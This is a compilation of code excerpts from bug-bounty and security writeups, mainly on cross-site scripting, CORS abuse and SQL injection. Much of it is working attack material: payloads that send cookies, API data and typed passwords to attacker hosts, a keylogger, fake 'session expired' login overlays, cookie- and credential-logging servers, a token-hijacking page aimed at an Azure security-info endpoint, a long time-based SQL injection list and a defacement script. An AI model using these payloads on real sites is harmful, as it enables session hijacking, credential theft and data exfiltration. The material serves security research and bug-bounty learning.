- Source: `telegram writeups (verbatim excerpts)`

```
id: cors-misconfig
info:
  name: CORS Misconfiguration
  author: c4rrilat0r
  severity: info
  tags: cors,generic,misconfig
http:
  - raw:
      - |
        GET  HTTP/1.1
        Host: {{Hostname}}
        Origin: {{cors_origin}}
    payloads:
      cors_origin:
        - "https://{{tolower(rand_base(5))}}.{{RDN}}" # Find domain in RDN with Misconfiguration
    stop-at-first-match: true
    matchers:
      - type: dsl
        name: arbitrary-origin
        dsl:
          - "contains(tolower(header), 'access-control-allow-origin: {{cors_origin}}')"
          - "contains(tolower(header), 'access-control-allow-credentials: true')"
        condition: and
```

## 283. XSS on out of scope domain? CORS is your secret weapon!
- Source: `telegram writeups (verbatim excerpts)`

```
url= 'https://www.redacted.com/profile'; 
fetch(url ,{credentials:`include`}) // To send the cookies in the request
  .then(response=>{return(response.text());}) 
  .then(data=>alert(JSON.stringify(JSON.parse(data)[`user`])));
```

## 284. Cross-Site Scripting (XSS) Vulnerabilities:
- Source: `telegram writeups (verbatim excerpts)`

```
POST /post/comment HTTP/1.1
Host: vulnerable-website.com
Content-Length: 100
```

## 285. Cross-Site Scripting (XSS) Vulnerabilities:
- Source: `telegram writeups (verbatim excerpts)`

```
Select your language:
<select><script>
document.write("<OPTION value=1>"+decodeURIComponent(document.location.href.substring(document.location.href.indexOf("default=")+8))+"</OPTION>");
document.write("<OPTION value=2>English</OPTION>");
</script></select>
```

## 286. Cross-Site Scripting (XSS) Vulnerabilities:
- Source: `telegram writeups (verbatim excerpts)`

```
// Encode output before rendering
$output = "<script>alert('XSS');</script>";
echo htmlspecialchars($output, ENT_QUOTES, 'UTF-8');
```

## 287. Hello Everyone, we are back again!
- Source: `telegram writeups (verbatim excerpts)`

```
for (let i = 500; i--;) {
  document.cookie = `overflow${i}=${i}; path=/; domain=.company.com; Secure`;
}
```

## 288. Silent Sabotage: Exploiting Stored XSS in a Chat Feature
- Source: `telegram writeups (verbatim excerpts)`

```
from http.server import BaseHTTPRequestHandler, HTTPServer
class LogRequests(BaseHTTPRequestHandler):
    def do_GET(self):
        print(self.path)  # Logs stolen cookies
        self.send_response(200)
        self.end_headers()
server = HTTPServer(('0.0.0.0', 8080), LogRequests)
server.serve_forever()
```

## 289. **XSS Nedir ve Neden Hâlâ Tehlikeli? | Bir Siber Güvenlik Öğrencisinin Notları**
- Source: `telegram writeups (verbatim excerpts)`

```
<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:white;z-index:9999">
  <h3>Session expired</h3>
  <input placeholder="Username">
  <input type="password" placeholder="Password">
  <button onclick="fetch('https://attacker.com/steal?u='+document.querySelectorAll('input')[0].value+'&p='+document.querySelectorAll('input')[1].value)">
    Login
  </button>
</div>
```

## 290. **XSS Nedir ve Neden Hâlâ Tehlikeli? | Bir Siber Güvenlik Öğrencisinin Notları**
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
fetch("/api/user")
  then(res => res.json())
    then(data => {
      fetch("https://attacker.com/collect", {
        method: "POST",
         body: JSON.stringify(data)
    });
  });
</script>
```

## 291. **XSS Nedir ve Neden Hâlâ Tehlikeli? | Bir Siber Güvenlik Öğrencisinin Notları**
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- XSS Chain Example: Session Hijacking + API Abuse -->
<script>
// 1. Kullanıcının session bilgisi değil, API verisi hedefleniyor
fetch("/api/account")
  then(res => res.json())
    then(data => {
    // 2. Saldırgan veriyi dışarı exfiltrate ediyor
    navigator.sendBeacon(
      "https://attacker.example/collect",
      JSON.stringify({
        account: data,
        cookies: document.cookie,
        url: location.href
      })
    );
    // 3. Sessizce DOM manipülasyonu (kullanıcı fark etmez)
    document.body.innerHTML =
      "<h2>Security Check Required</h2>" +
      "<p>Please re-login to continue</p>";
  });
</script>
```

## 292. Hey folks, I'm thrilled to see you all here!
- Source: `telegram writeups (verbatim excerpts)`

```
document.onkeypress = function(e) {
    if (typeof k === 'undefined') {
        k = "";
    }
    k = k + String.fromCharCode(e.which);
    fetch("//{Your_Server_address}?k=" + k);
    this.remove();
};
k=""
```

## 293. Find XSS on the Fly 🔥( Full guide )
- Source: `telegram writeups (verbatim excerpts)`

```
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">
   <polygon id="triangle" points="0,0 0,50 50,0" fill="#009900" stroke="#004400"/>
   <script type="text/javascript">
      alert('xss');
   </script>
</svg>
```

## 294. 🛡️ **How I Emulated a Real XSS Vulnerability with Just an** **<img>** **Tag — A Practical Guide to Understanding XSS"**
- Source: `telegram writeups (verbatim excerpts)`

```
<div id="results"></div>
<script>
  const params = new URLSearchParams(window.location.search);
  const userInput = params.get("query");
  if (userInput) {
    document.getElementById("results").innerHTML = "You searched for: " + userInput;
  }
</script>
```

## 295. - **Author/Published (RSS):** Assiliyassine / Tue, 24 Nov 2026 23:26:30 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
(function () {
    window.alert(document.cookie);
    console.log(document.cookie);
})();
```

## 296. Escalating Impact
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- Reflection in POST request -->
<html>
  <body onload='document.forms["registrationForm"].submit();'>
    <form action='https://served.from.server/endpoint' injected='meloz'
          action='javascript:alert(1);'
          test='/theRest/Of/TheEndpoint' method='POST' id='registrationForm'
          name='registrationForm' target='_self' >
      <input type='submit'>
    </form>
  </body>
</html>
```

## 297. Escalating Impact
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- Reflection in POST request -->
<html>
  <body onload='document.forms["registrationForm"].submit();'>
    <form action='https://served.from.server/endpoint' injected='meloz'
          oncontentvisibilityautostatechange='alert(1)'
          style='content-visibility:auto'
          test='/theRest/Of/TheEndpoint' method='POST' id='registrationForm'
          name='registrationForm' target='_self' >
      <input type='submit'>
    </form>
  </body>
</html>
```

## 298. Escalating Impact
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- Reflection in POST request -->
<html>
  <body onload='document.forms["registrationForm"].submit();'>
    <form action='https://served.from.server/endpoint' injected='meloz'
          onfocus='alert(1)' tabindex='1'
          test='/theRest/Of/TheEndpoint' method='POST' id='registrationForm'
          name='registrationForm' target='_self' >
      <input type='submit'>
    </form>
  </body>
</html>
```

## 299. Escalating Impact
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
    <form id="csrfPOC" action="https://account.activedirectory.windowsazure.com/proofup.aspx?X-clinet-Ver=8.0.1'injected='meloz'onfocus='alert(1)'tabindex='1'test='#registrationForm" method="POST">
      <input type="hidden" name="flowtoken" value="{FLOWTOKEN}" />
      <input type="hidden" name="pru" value="{PRU}" />
      <input type="hidden" name="request" value="{REQUEST}" />
      <input type="hidden" name="canary" value="{CANARY}" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      document.forms["csrfPOC"].submit();
    </script>
</html>
```

## 300. Escalating Impact
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- Reflection in POST request -->
<html>
  <body onload='document.forms["registrationForm"].submit();'>
    <form action='https://served.from.server/path?brkrVer=8.0.1'
          injected='meloz' onfocus='alert(1)' autofocus='' tabindex='1' 
          test='/theRest/Of/TheEndpoint' method='POST' id='registrationForm'
          name='registrationForm' target='_self' >
      <input type='submit'>
    </form>
  </body>
</html>
```

## 301. Escalating Impact
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- Reflection in POST request -->
<html>
  <body onload='document.forms["registrationForm"].submit();'>
    <form action='https://served.from.server/path?brkrVer=8.0.1'
          id='melotover' name='melotover' tabindex='1'
          onfocus='alert(document.domain)' autofocus=''
          test='/theRest/Of/TheEndpoint' method='POST'
          id='registrationForm' name='registrationForm' target='_self' >
      <input type='submit'>
    </form>
  </body>
</html>
```

## 302. Escalating Impact
- Source: `telegram writeups (verbatim excerpts)`

```
content = btoa(document.forms[0].innerHTML);
f = document.createElement("form");
f.method = "post";
f.action = "https://{YOUR_SERVER}/POC.php?userID=".concat(Date.now());
i = document.createElement('input');
i.name = "data";
i.value = content;
f.appendChild(i);
document.body.appendChild(f);
f.submit();
```

## 303. Escalating Impact
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
if (isset($_GET['userID'])
  && !empty($_GET['userID'])
  && ctype_digit($_GET['userID'])) {
     $filename = "user_" . $_GET['userID'];
}else{
  die("Error");
}
if ($_SERVER['REQUEST_METHOD'] === "POST") {
 $data = file_get_contents("php://input");
 !empty($data) && file_put_contents($filename, $data);
 echo "good luck!";
}else{
 $fileContent = file_get_contents($filename);
 if (preg_match('/data=([A-Za-z0-9+\/=]+)/', $fileContent, $matches)) {
     $decodedValue = base64_decode($matches[1]);
     echo "
       <!DOCTYPE html>
       <html lang='en'>
       <head>
           <meta charset='UTF-8'>
           <title>Dashboard</title>
       </head>
       <body>
       <div style='text-align:center'>
           <form id='hijack'
            action='https://account.activedirectory.windowsazure.com/securityinfo?isOobe=False&brkr=&brkrVer=8.0.1.0&clientSku=ID_NET472&personality=&authMethods=&authMethodCount='
            method='POST'>
               " . $decodedValue . "
           </form>
           <button onclick='document.forms.hijack.submit();' type='submit'>Hijack!</button>
          </div>
       </body>
       </html>";
 }}
?>
```

## 304. Reflected Cross-Site Scripting (XSS) via POST request
- Source: `telegram writeups (verbatim excerpts)`

```
POST /endpoint HTTP/2  
Host: www.example.com  
Accept: */*  
Content-Length: 208  
{"modalData":{
    "image":"https://test.com",
    "title":"fooo",
    "price":"",
    "quantity":1,
    "subTotal":"",
"totalQuantity":1,
"loyaltyPionts":25
  }
}
```

## 305. Reflected Cross-Site Scripting (XSS) via POST request
- Source: `telegram writeups (verbatim excerpts)`

```
POST /endpoint HTTP/2  
Host: www.example.com  
Accept: */*  
Content-Length: 208  
{"modalData":{
    "image":"https://test.comRezk1><",
    "title":"foooRezk2><",
    "price":"Rezk3><",
    "quantity":"1Rezk4><",
    "subTotal":"Rezk5><",
"totalQuantity":"Rezk6><",
"loyaltyPionts":"Rezk7><"
  }
}
```

## 306. Discovering 10 XSS Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
"><svg+onload=alert&#x60"1 
"><svg+onload=alert&#x2B"1 
"><svg+onload=alert&#x5C"1 
"><svg+onload=alert&#x99"1 
"><svg+onload=alert&#x92"1 
"><svg onload=alert&#x27;#x00000040"1")> 
"><svg+onload=alert&#x8F"1 
"><SVG ONLOAD=alert(document.domain)> 
"><svg+onload=alert&#x45"1 
"><svg onload=alert@"1")>
```

## 307. Exploiting PostMessage for cool XSS vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
<head>
    <title>site1</title>
 <meta charset="utf-8" />
<script>
var child;
function openChild() {child = window.open('2.html', 'popup', 'height=300px, width=500px');
  
}
function sendMessage(){
    let msg={url : "1.html"};
    child.postMessage(msg,'*')
    child.focus();
}</script>
</head>
<body>
    <form>
        <fieldset>
            <input type='button' id='btnopen' value='Open child' onclick='openChild();' />
            <input type='button' id='btnSendMsg' value='Send Message' onclick='sendMessage();' />
        </fieldset>
    </form>
</body>
</html>
```

## 308. Exploiting PostMessage for cool XSS vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
<head>
    <title>site2</title>
    <meta charset="utf-8" />
    <script>
    window.addEventListener("message", (event)=>{
         document.getElementById("redirection").href=`${event.data.url}`;
      
    });function closeMe() {
        try {window.close();
        } catch (e) { console.log(e) }
        try {self.close();
        } catch (e) { console.log(e) }}
    </script>
</head>
<body>
    <form>
        <h1>Recipient of postMessage</h1>
            <fieldset>
                <a type='text' id='redirection' href=''>Go back</a>
                <input type='button' id='btnCloseMe' value='Close me' onclick='closeMe();' />
            </fieldset>
   
    </form>
</body>
</html>
```

## 309. Exploiting PostMessage for cool XSS vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
<head>
    <title>XSS Exploitation</title>
 <meta charset="utf-8" />
</head>
<body>
    
 <iframe id="frame" src="2.html" ></iframe>
 <script>
 	
	let msg={url : "javascript:prompt(XSS)"};
	var iFrame = document.getElementById("frame")
	iFrame.contentWindow.postMessage(msg, '*');
</script>
</body>
</html>
```

## 310. 16.4 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
<style>
 iframe {
  position:relative;
  width: 1000px;
  height: 900px;
  opacity: 0.000001;
  z-index: 2;
 }
 div {
  position:absolute;
  top: 815px;
  left: 40px;
  z-index: 1;
 }
</style>
<div>Click Here to Login</div>
<iframe
src="https://YOUR-LAB-ID.web-security-academy.net/feedback?name=<img src=1 onerror=print()>&email=hacker@attacker-website.com&subject=test&message=test#feedbackResult"></iframe>
```

## 311. How I Got $5,000 for Out-of-Scope XSS
- Source: `telegram writeups (verbatim excerpts)`

```
function cors() {
  var xhttp = new XMLHttpRequest();
  xhttp.onreadystatechange = function() {
    if (this.readyState == 4 && this.status == 200) {
      document.getElementById("demo").innerHTML = alert(this.responseText);
    }
  };
  xhttp.onload = cors;
  xhttp.open("GET", "https://www.target.com/api/me", true);
  xhttp.withCredentials = true;
  xhttp.send();
}
cors();
```

## 312. Misconfiguration Leads to P1 XSS
- Source: `telegram writeups (verbatim excerpts)`

```
document.title = "HELLO FROM MCHKLT";
alert(document.domain);
```

## 313. How Could a Self-XSS end with $$$$
- Source: `telegram writeups (verbatim excerpts)`

```
POST /login HTTP/2
Host: www.example.com
loginID=attacker@gmail.com&password=xxx123
```

## 314. How Could a Self-XSS end with $$$$
- Source: `telegram writeups (verbatim excerpts)`

```
POST /login HTTP/2
Host: www.example.com
Data={"eventName":"login","remember":false,"UID":"9046b58424b84429ab2d5b811baer3xc",
"profile":{"firstName":"<svg+Only=1+onload=alert(1)>","lastName":"sssss","email":"attacker@gmail.com","zip":"55551"},
"data":{"phoneNumber":"2111443343","smsOptin":false,"dateOfBirth":"11/11/1999","emailOptin":true}}
```

## 315. How Could a Self-XSS end with $$$$
- Source: `telegram writeups (verbatim excerpts)`

```
POST /login HTTP/2
Host: www.example.com
Data={"eventName":"login","remember":false,"UID":"9046b58424b84429ab2d5b811baer3xc",
"profile":{"firstName":"","lastName":"sssss","email":"attacker@gmail.com","zip":"55551"},
"data":{"phoneNumber":"2111443343","smsOptin":false,"dateOfBirth":"11/11/1999","emailOptin":true}}
```

## 316. [HTB_Academy] Cross-Site Scripting (XSS)
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
if (isset($_GET['username']) && isset($_GET['password'])) {
    $file = fopen("creds.txt", "a+");
    fputs($file, "Username: {$_GET['username']} | Password: {$_GET['password']}\n");
    header("Location: http://SERVER_IP/phishing/index.php");
    fclose($file);
    exit();
}
?>
```

## 317. [HTB_Academy] Cross-Site Scripting (XSS)
- Source: `telegram writeups (verbatim excerpts)`

```
"><script src=http://10.10.14.46:3333/></script>
"><script src=http://10.10.14.46:3333/></script>
"><script src=http://10.10.14.46:3333/></script>
"><script src=http://10.10.14.46:3333/></script>
```

## 318. [HTB_Academy] Cross-Site Scripting (XSS)
- Source: `telegram writeups (verbatim excerpts)`

```
"><script src=http://10.10.14.46:3333/fullname></script>
"><script src=http://10.10.14.46:3333/username></script>
"><script src=http://10.10.14.46:3333/password></script>
"><script src=http://10.10.14.46:3333/url></script>
```

## 319. [HTB_Academy] Cross-Site Scripting (XSS)
- Source: `telegram writeups (verbatim excerpts)`

```
"><script src=http://10.10.14.46:3333/coment></script>
"><script src=http://10.10.14.46:3333/name></script>
"><script src=http://10.10.14.46:3333/url></script>
```

## 320. I got XSS in a million websites
- Source: `telegram writeups (verbatim excerpts)`

```
sub _http_invalid_params_err ($why) {
    return Cpanel::Exception::create_raw( 'cpsrvd::BadRequest', $why );
}
```

## 321. I got XSS in a million websites
- Source: `telegram writeups (verbatim excerpts)`

```
http://example.com/cpanelwebcall/<img%20src=x%20onerror="prompt(1)">aaaaaaaaaaaa
http://example.com:2082/cpanelwebcall/<img%20src=x%20onerror="prompt(1)">aaaaaaaaaaaa
http://example.com:2086/cpanelwebcall/<img%20src=x%20onerror="prompt(1)">aaaaaaaaaaaa
http://example.com:2082/cpanelwebcall/<img%20src=x%20onerror="prompt(1)">aaaaaaaaaaaa
```

## 322. XSS in nodejs application
- Source: `telegram writeups (verbatim excerpts)`

```
{
  username: 'attacker',
  avatar: '<img src="x" onerror="alert(\'XSS\')">'
}
```

## 323. Explaining vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <script>alert("hello world!");</script>
</html>
```

## 324. Explaining vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- First payload example -->
<img src="test" onerror="alert('hello world!');"> (1)
<!-- Second payload example-->
<button onmouseover="alert('xss');">xss</button> (2)
```

## 325. Explaining vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
<scrip<script>t>
alert("hello");
</scrip</script>t>
```

## 326. Mastering Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
XOR(if(now()=sysdate(),sleep(7),0))XOR%23
'or sleep(7)--#
'or sleep(7)#
'or sleep(7)='#
'or sleep(7)='--
'/*F*/or/*F*/sleep(7)='
'or sleep(7)--%23
'or sleep(7)%23
'or sleep(7);%00
or sleep(7)--+-
or sleep(7)#
'/*f*/or/*f*/sleep/*f*/(7)--#
'/*f*/or/*f*/sleep/*f*/(7)#
or sleep(7)%23
'/*f*/or/*f*/sleep/*f*/(7)--%23
'/*f*/or/*f*/sleep/*f*/(7)%23
'/*f*/or/*f*/sleep/*f*/(7);%00
or/*f*/sleep/*f*/(7)--+-
or/*f*/sleep/*f*/(7)#
'XOR(if(now()=sysdate(),sleep(7),0))XOR'
'OR(if(now()=sysdate(),sleep(7),0))--#
'OR(if(now()=sysdate(),sleep(7),0))#
or/*f*/sleep/*f*/(7)%23
'OR(if(now()=sysdate(),sleep(7),0))--%23
'OR(if(now()=sysdate(),sleep(7),0))%23
'OR(if(now()=sysdate(),sleep(7),0));%00
OR(if(now()=sysdate(),sleep(7),0))--+-
OR(if(now()=sysdate(),sleep(7),0))#
OR(if(now()=sysdate(),sleep(7),0))%23
'WAITFORDELAY'0:0:7';%00
'WAITFORDELAY'0:0:7'#
'WAITFORDELAY'0:0:7'%23
'WAITFORDELAY'0:0:7';%00
WAITFORDELAY'0:0:7'#
WAITFORDELAY'0:0:7'%23
WAITFORDELAY'0:0:7'--+-
'WAITFORDELAY'0:0:7'--+-
'WAITFORDELAY'0:0:7'='
\/*F*/or/*f*/sleep(7)%23
'/*f*/OR/*f*/pg_sleep(7)#
'/*f*/OR/*f*/pg_sleep(7)%23
'/*f*/OR/*f*/pg_sleep(7);%00
/*f*/OR/*f*/pg_sleep(70)--+-
/*f*/OR/*f*/pg_sleep(70)#
/*f*/OR/*f*/pg_sleep(70)%23
'/*f*/OR/*f*/pg_sleep(7)=';%00
\)/*F*/or/*f*/sleep(7)%23
\)/*F*/or/*f*/sleep(7)%23
%E2%84%A2%27/*F*/or/*f*/sleep(7)%23
%E2%84%A2%27/*F*/or/*f*/pg_sleep(7)%23
%E2%84%A2%22/*F*/or/*f*/pg_sleep(7)%23
%E2%84%A2%22/*F*/or/*f*/sleep(7)%23
%E2%84%A2%22/*F*/or/*f*/sleep(7)--+-
%E2%84%A2\)/*F*/or/*f*/sleep(7)--+-
%E2%84%A2%27)/*F*/or/*f*/sleep(7)--+-
%E2%84%A2'/*F*/or/*f*/sleep(7)='
%E2%84%A2')/*F*/or/*f*/sleep(7)='
payload for testing HTML/XSS/IFRAME/ATO/PHISHING
HTMLi:
<font color="red">ERROR 1064 (42000): You have an error in your SQL syntax;
RXSS:
<img src/onerror=prompt(document.cookie)>
IFrame:
"><iframe src="https://www.cia.gov/" style="border: 0; position:fixed; top:0; left:0; right:0; bottom:0; width:100%; height:100%">
ATO:
<img src=x  onerror="document.location='http://o0p70yehe4avf6728g095671asgj49sy.oastify.com?c='+document.cookie;" />
PHISHING:
<h3>Please login to proceed</h3> <form action=http://zgj49ubrlvka5wgrek9bc0eryi49s0io7.oastify.com>
Username:<br><input type="username" name="username"></br>Password:<br><input type="password" name="password"></br><br>
<input type="submit" value="Login"></br>
```

## 327. How to Earn $50k Finding Critical Vulnerabilities in Bug Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
// Example of a simple XSS test payload
<script>alert('Potential XSS vulnerability!')</script>
```

## 328. Cisco Finesse Remote File Inclusion (CVE-2024–20405)
- Source: `telegram writeups (verbatim excerpts)`

```
<?xml version="1.0" encoding="UTF-8" ?>
<Module>
<ModulePrefs title="__MSG_default_gadget_title__" height="0" >
    <Require feature="pubsub-2" />
    <Require feature="settitle" />
    <Require feature="setprefs" />
    <Require feature="dynamic-height" />
    <Require feature="views" />
    <Optional feature="content-rewrite">
        <!-- these files will be directly served by cuic, not through shindig -->
        <Param name="exclude-url">cuicui/gadget/report-gadget.min.js</Param>
        <Param name="exclude-url">cuicui/gadget/report-gadget.min.css</Param>
        <Param name="exclude-url">desktop/assets/js/finesse.min.js</Param>
        <Param name="exclude-url">desktop/scripts/js/ccbu-third-party.min.js</Param>
      <Param name="exclude-url">desktop/scripts/fonts/Cisco_Toolkit_Icons.woff</Param>
      <Param name="exclude-url">desktop/scripts/fonts/CiscoSansTTRegular.woff</Param>
      <Param name="exclude-url">desktop/scripts/fonts/Cisco_Toolkit_Icons.woff2</Param>
      <Param name="exclude-url">desktop/scripts/fonts/Cisco_Toolkit_Icons.eot</Param>
    </Optional>
   
</ModulePrefs>
    <UserPref name="scheme" display_name="scheme" default_value=""/>
    <UserPref name="host" display_name="host" default_value=""/>
    <UserPref name="hostPort" display_name="hostPort" default_value=""/>
  <Content type="html" view="default,canvas">
   
    <![CDATA[
    <!DOCTYPE html>
    <head>
        <meta http-equiv="X-UA-Compatible" content="IE=edge" />
        <meta charset="UTF-8" />
        <script type="text/javascript">
            alert("From RFI To XSS")
        </script>
    </head>
    <body class="claro" >
    <h1>Cisco Finesse v12.6</h1>
    </body>
    ]]>
  </Content>
</Module>
```

## 329. I Found Google’s Blind Spot. They Called It “Not a Vulnerability.” I’m 19.
- Source: `telegram writeups (verbatim excerpts)`

```
async function invisibleCommentScraper() {
    const changes = ["4035084", "4035185", "4035168"];
    for (let id of changes) {
        const url = `${window.location.origin}/changes/${id}/comments`;
        try {
            let res = await fetch(url);
            let text = await res.text();
            let data = JSON.parse(text.replace(")]}'", ""));
            // Hunting for secrets, paths, or internal tokens in the cache
            for (let file in data) {
                data[file].forEach(c => {
                    if (c.message.match(/bin|google|token|key|password|loas|blade/i)) {
                        console.log(`[!!!] SECRET FOUND IN CACHE (Change ${id}, File: ${file})`);
                    }
                });
            }
        } catch (e) { /* Error handling */ }
    }
}
invisibleCommentScraper();
```

## 330. Why location.href Isn’t Just a Redirect
- Source: `telegram writeups (verbatim excerpts)`

```
// URL in the browser bar is: https://example.com/redirect?url=https://safe.com
function redirect() {
  const params = new URLSearchParams(location.search);
  const dest = params.get('url');
  location.href = dest;
}
redirect();
```

## 331. Why location.href Isn’t Just a Redirect
- Source: `telegram writeups (verbatim excerpts)`

```
// Fix attempt A
function redirect() {
  const dest = params.get('url');
  if (dest.includes('javascript')) {
    return;
  }
  location.href = dest;
}
// Fix attempt B
function redirect() {
  const dest = params.get('url');
  location.href = encodeURIComponent(dest);
}
// Fix attempt C
function redirect() {
  const dest = params.get('url');
  if (!dest.startsWith('http')) {
    return;
  }
  location.href = dest;
}
```

## 332. How a Forgotten Apache Tomcat Instance Led to Session Hijacking on a Government Server
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/2.0
Host: [redacted].oast.fun
stolen_cookie=532ED9BB6E75FC0E1276BF5C22CED2C4
poc=clickjacking-cookie-theft
target=http://14.139.119.23:8080/examples/servlet/CookieExample
ua=Mozilla/5.0 (X11; Linux x86_64; rv:145.0) Gecko/20100101 Firefox/145.0
```

## 333. As Luck Would Have It — tales of good fortune in bug bounty
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "resource": {
    "partner": "redacted",
    "dataCenter": "redacted",
    "environment": "redacted",
    "accountHash": redacted,
    "shardKey": redacted,
    "date": "2013-09-06T15:26:34.548-0700",
    "processorRef": "http://api.target.com/payment/processors",
    "currencyCode": "USD",
    "accountId": "target.com-redacted",
    "orderId": 1234,
    "resultCode": "Ok",
    "transactionId": "1234",
    "processorRespCode": "2100",
    "processorServer": "https://redacted.com",
    "processorClient": "prd2-app4",
    "transactionType": "CaptureCreditCardAuth",
    "creditCard": {
      "oid": "target.com-1234",
      "expmonth": "4",
      "expyear": "2014",
      "fullname": "Redacted",
      "cardtype": "MC",
      "accountoid": "target.com-1234",
      "typeName": "paymentType",
      "firstname": "Redacted",
      "lastname": "Redacted",
      "street1": "Redacted",
      "street2": "",
      "city": "Redacted",
      "state": "Redacted",
      "country": "Redacted",
      "postalcode": "Redacted",
      "_id": "target.com-1234",
      "accountId": "target.com-1234"
    },
    "otcBreadcrumb": "redacted",
    "_id": 1234,
    "request": "redacted",
    "response": "redacted",
    "deleted": false,
    "testAccount": false,
    "functionalTest": false,
    "beforeInitiateBidContexts": false,
    "items": [],
    "storeAddress": false,
    "addressExists": true
  }
}
```

## 334. How I found Bug on NASA
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
document.head.innerHTML = `<style>* {
  margin: 0;
  padding: 0;
}
.hacked {
  background: black;
  color: lime;
  height: 100vh;
  
  display: flex;
  justify-content: center;
  align-items: center;
  text-align: center;
  font-size: 3rem;
}</style>`;
document.body.innerHTML = `
<div class="hacked">
  <h1>Hacked By PSYCHOMONG HACKER</h1>
</div>
`;
window.addEventListener('click', e => alert('You have been hacked by PSYCHOMONG INDIA, TEST YOU, INDIAN HACKER NEVER UNDERESTIMATE US'));
</script>
```

## 335. Bug Bounty Öğrenme Serüvenim
- Source: `telegram writeups (verbatim excerpts)`

```
1)---------------------------------------------------------------------------------------------------
İlk olarak XssPy toolunu analiz edeceğim. "http://127.0.0.1:9090/xss3.php?username=" adresine tarama yapacağım. Programımız öncelikle url üzerindeki tüm subdomainleri tarıyor. Daha sonra urlmizin sonu black listteki uzantılarla bitiyorsa taramaya uygun değil diyor ve diğer url'ye geçiyor. Blacklist şu şekilde:
blacklist = ['.png', '.jpg', '.jpeg', '.mp3', '.mp4', '.avi', '.gif', '.svg', '.pdf']
Eğer blacklist kontrolünü geçtiyse mechanize kütüphanesi ile oluşturduğu browser ile urlmizi açıyor. Daha sonra url üzerindeki formları listeliyor ve hepsine tek tek payloadları uygulamaya başlıyor. Payload listemiz şu şekilde: 
payloads = ['<svg "ons>', '" onfocus="alert(1);', 'javascript:alert(1)']
Payloadlarımız herhangi bir encode işlemine veya filtreleme işlemine uğramadan response içinde gözüküyorsa XSS zaafiyetinin varlığı olasıdır. Programımız da bunu kontrol ediyor ve response içinde payloadımızı bulursa "XSS found" mesajını ekrana basıyor.
2)---------------------------------------------------------------------------------------------------
İkinci olarak xssFinder toolunu analiz edeceğim. "http://127.0.0.1:9090/xss3.php?username=" adresine tarama yapacağım. Programımız öncelikle sistemdeki tüm linkleri Crawl ediyor. Crawl ederken dışarıya yönlendiren linkleri de crawl etmesin diye host tabanlı crawling işlemi uyguluyor. Sonra linklerdeki formları buluyor. Bunu yaparken simple_html_dom kütüphanesini kullanıyor. 
Bu toolumuz diğerlerinden biraz farklı çalışıyor. Payload aramak yerine XSS saldırılarında kullanılan kritik karakterleri arıyor. Bu kritik karakterler filtrelenmemiş işe yüksek ihtimal XSS zaafiyeti vardır prensibini izliyor. Bu kritik karakterler şu şekilde: 
$chars = ["'", '"', "<", ">"];
Bu karakterlerinden sayfa içinde bir sürü bulunabileceği için tararken karakterlere ön ek ekliyor. Böylece response kontrolü yaparken karakteri kendisinin gönderdiğini anlayacak. Daha sonra saldırıya başlıyor ve tüm inputlara payloadını yerleştirerek istekte bulunuyor. Response içerisinde analiz yaparak hangi karakterlerin encode edilip edilmediğine bakıyor. Eğer bizim kritik karakterlerimizden biri veya birileri encode edilmemiş ise XSS vulnerable olduğuna karar veriyor.
3)---------------------------------------------------------------------------------------------------
Üçüncü olarak XssScaner toolunu analiz edeceğim. "http://127.0.0.1:9090/xss3.php?username=" adresine tarama yapacağım. Programımız öncelikle girdiğimiz url'ye crawling ediyor ve 1. incelememizdeki gibi blacklist metodu ile yasaklı uzantılar ile bitip bitmediğini kontrol ediyor. Black list'imiz şöyle:
paichu=['.css','.js?','.gif','.jpg','.png','.swf']
Bu programımızın farkı ise input aramıyor ve tüm saldırıyı URL üzerinden yapıyor. URL kontrolünü tamamladıktan sonra payloadları denemeye başlıyor ve response içinde encode işlemine uğramayan bir payload bulursa url ve işe yarayan payloadı ekrana yazdırıyor. Payloadlar şu şekilde: 
xsscases=['"/>"><body onload=alert(1)>','alert(1)','>\'>\"><script>window.a==1?1:alert(a=1)</script>','--></script><script>window.a==1?1:alert(a=1)</script>','\';alert(1);\'','</script><script>alert(1);//']
```

## 336. Bug Bounty Öğrenme Serüvenim
- Source: `telegram writeups (verbatim excerpts)`

```
Burp ile xss1.php'ye manual saldırı yapacağım. 
Öncelikle Burp browserini açıyorum ve xss1.php'ye girip username form'uma bir veri giriyorum. 
Daha sonra Burp->Proxy->HTTP history sekmesine giriyorum ve forma veri girdiğim requeste sağ tıklayıp Intruder'a gönderiyorum. 
Intruder'ı username'e saldırı yapacak şekilde ayarlıyorum. URL encode ayarını kapatıyorum ve error handling ayarını yapıyorum. 
XSS tespiti için ise Grep-Payloads checkbox'ını işaretliyorum. 
Grep-Payloads sayesinde xss zaafiyeti olasılığı olan isteklerin yanında True yazacak.
Burp ile open redirect tespitini ise şöyle yaptım. 
Test yapacağım site üzerinde burp web browseri ile dolaşıyorum ve daha sonra Target->Site map sekmesine tıklıyorum ve status code'a filtering işlemi uyguluyorum. 
